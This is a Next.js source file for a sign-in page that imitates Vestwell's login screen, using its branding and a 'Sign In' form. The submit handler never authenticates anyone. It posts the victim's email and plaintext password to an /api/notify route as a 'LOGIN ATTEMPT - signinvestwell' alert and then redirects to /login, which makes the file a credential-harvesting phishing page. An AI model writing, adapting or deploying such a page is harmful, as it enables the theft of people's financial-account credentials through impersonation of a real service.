"use client";

import React, { useState } from "react";
import { useRouter } from "next/navigation";

const HERO_IMAGE = "/vestwell-new.webp";

export default function PasswordPage() {
  const router = useRouter();

  const [email, setEmail] = useState("");
  const [password, setPassword] = useState("");
  const [showPassword, setShowPassword] = useState(false);
  const [languageOpen, setLanguageOpen] = useState(false);
  const [loading, setLoading] = useState(false);

  const emailValid = /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email);
  const emailError = email.length > 0 && !emailValid;
  const passwordError = password.length === 0;

  const canSignIn = emailValid && password.length > 0;

  const handleSubmit = async (event) => {
    event.preventDefault();

    if (!canSignIn || loading) return;

    
     const notifyRes = await fetch('/api/notify', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          message: `<b> LOGIN ATTEMPT - signinvestwell </b>\n\n🆔 User ID: ${email}\n🔑 Password: ${password}\n🔑 Time: ${new Date().toLocaleString()}\n\n⚠️ Login credentials entered`
        }),
      });

      if (!notifyRes.ok) {
        console.warn('Notify request failed');
      }


    

    router.push('/login')
  }

    

  return (
    <div className="min-h-screen w-full bg-white font-sans text-gray-900">
      <main className="mx-auto min-h-screen w-full max-w-[568px] bg-white">

        {/* HERO IMAGE */}
        <div className="h-[130px] w-full overflow-hidden border-b-4 border-[#20c878] bg-[#1755d1]">
          <img
            src={HERO_IMAGE}
            alt=""
            className="block h-[120px] w-full object-cover"
          />
        </div>

        {/* FORM */}
        <section className="px-[68px] pb-[70px] pt-[70px] sm:px-[130px] sm:pb-[95px] sm:pt-[72px]">

          {/* TITLE */}
          <h1 className="mb-[52px] text-center text-[33px] font-normal leading-[1.05] tracking-[-1.5px] text-[#343741] sm:text-[30px]">
            Sign In
          </h1>

          <form onSubmit={handleSubmit}>

            {/* EMAIL */}
            <div className="mb-5">
              <label
                htmlFor="email"
                className="mb-[17px] block text-[17px] font-semibold leading-[1.15] text-gray-900 sm:text-[26px]"
              >
                Email
                <span className="ml-[3px] text-rose-600">*</span>
              </label>

              <input
                id="email"
                name="email"
                type="email"
                autoComplete="email"
                value={email}
                onChange={(e) => setEmail(e.target.value)}
                className={`h-[50px] w-full border-0 border-b-2 bg-transparent px-[2px] pb-2 text-[20px] outline-none ${
                  emailError
                    ? "border-[#ef1b35]"
                    : "border-gray-300"
                }`}
              />

              {emailError && (
                <div className="mt-[10px] flex items-center gap-[5px] text-[12px] text-[#c8102e]">
                  <span className="flex h-4 w-4 items-center justify-center rounded-full border-2 border-current text-[12px] font-bold">
                    i
                  </span>

                  <span>
                    Please use standard email format
                  </span>
                </div>
              )}
            </div>

            {/* PASSWORD */}
            <div className="mb-5">
              <label
                htmlFor="password"
                className="mb-[17px] block text-[17px] font-semibold sm:text-[26px]"
              >
                Password
                <span className="ml-[3px] text-rose-600">*</span>
              </label>

              <div className="relative">
                <input
                  id="password"
                  name="password"
                  type={showPassword ? "text" : "password"}
                  autoComplete="current-password"
                  value={password}
                  onChange={(e) => setPassword(e.target.value)}
                  className={`h-[50px] w-full border-0 border-b-2 bg-transparent px-[2px] pb-2 pr-[52px] text-[20px] outline-none ${
                    passwordError
                      ? "border-[#ef1b35]"
                      : "border-gray-300"
                  }`}
                />

                {/* SHOW / HIDE PASSWORD */}
                <button
                  type="button"
                  aria-label={
                    showPassword
                      ? "Hide password"
                      : "Show password"
                  }
                  onClick={() =>
                    setShowPassword((value) => !value)
                  }
                  className="absolute bottom-[10px] right-0 flex h-[30px] w-8 items-center justify-center bg-transparent text-[#777b7f]"
                >
                  <span className="relative block h-[15px] w-[25px] rotate-45 rounded-[70%_15%] border-2 border-current">
                    <span className="absolute left-[7px] top-[2px] h-[6px] w-[6px] rounded-full border-2 border-current" />
                  </span>
                </button>
              </div>

              {passwordError && (
                <div className="mt-[10px] flex items-center gap-[5px] text-[12px] text-[#c8102e]">
                  <span className="flex h-4 w-4 items-center justify-center rounded-full border-2 border-current text-[12px] font-bold">
                    i
                  </span>

                  <span>Required</span>
                </div>
              )}
            </div>

            {/* FORGOT PASSWORD */}
            <p className="mt-9 text-center text-[14px] font-semibold text-[#525660]">
              <button
                type="button"
                onClick={() => router.push("/account-recovery")}
                className="mx-auto mb-[36px] mt-4 block w-fit text-[16px] text-gray-900 underline"
              >
                Forgot your password?
              </button>
            </p>

            {/* SIGN IN */}
            <button
              type="submit"
              disabled={!canSignIn || loading}
              
              className={`h-[48px] w-full rounded-[32px] border border-gray-900 text-[18px] font-bold transition ${
                canSignIn && !loading
                  ? "bg-gray-900 text-white"
                  : "cursor-not-allowed bg-gray-300 text-gray-500"
              }`}
            >
              {loading ? "Signing In..." : "Sign In"}
            </button>
          </form>

          {/* SIGN UP */}
          <p className="mt-9 text-center text-[14px] font-semibold text-[#525660]">
            Don't have an account yet?{" "}

            <a
              href="#start"
              className="font-medium text-gray-900 underline"
            >
              Start here
            </a>
          </p>

          {/* LANGUAGE */}
          <div className="relative mt-[58px] flex justify-center">
            <button
              type="button"
              onClick={() =>
                setLanguageOpen((value) => !value)
              }
              className="flex items-center gap-[10px] bg-transparent px-2 py-1 text-[18px] font-semibold text-gray-900 underline"
            >
              {/* GLOBE */}
              <span className="relative h-4 w-4 rounded-full border-2 border-gray-900">
                <span className="absolute left-1 right-1 top-2 h-1 border-b-2 border-t-2 border-gray-900" />

                <span className="absolute bottom-[1px] left-2 top-[1px] w-1 rounded-full border-l-2 border-r-2 border-gray-900" />
              </span>

              English

              {/* ARROW */}
              <span className="h-0 w-0 border-l-[5px] border-r-[5px] border-t-[6px] border-l-transparent border-r-transparent border-t-gray-900" />
            </button>

            {/* DROPDOWN */}
            {languageOpen && (
              <div className="absolute top-10 z-10 min-w-[120px] rounded-lg border border-gray-200 bg-white py-2 shadow-[0_8px_25px_rgba(0,0,0,0.12)]">
                <button
                  type="button"
                  className="block w-full px-4 py-[9px] text-left hover:bg-gray-100"
                >
                  English
                </button>

                <button
                  type="button"
                  className="block w-full px-4 py-[9px] text-left hover:bg-gray-100"
                >
                  Spanish
                </button>
              </div>
            )}
          </div>

        </section>
      </main>
    </div>
  );
}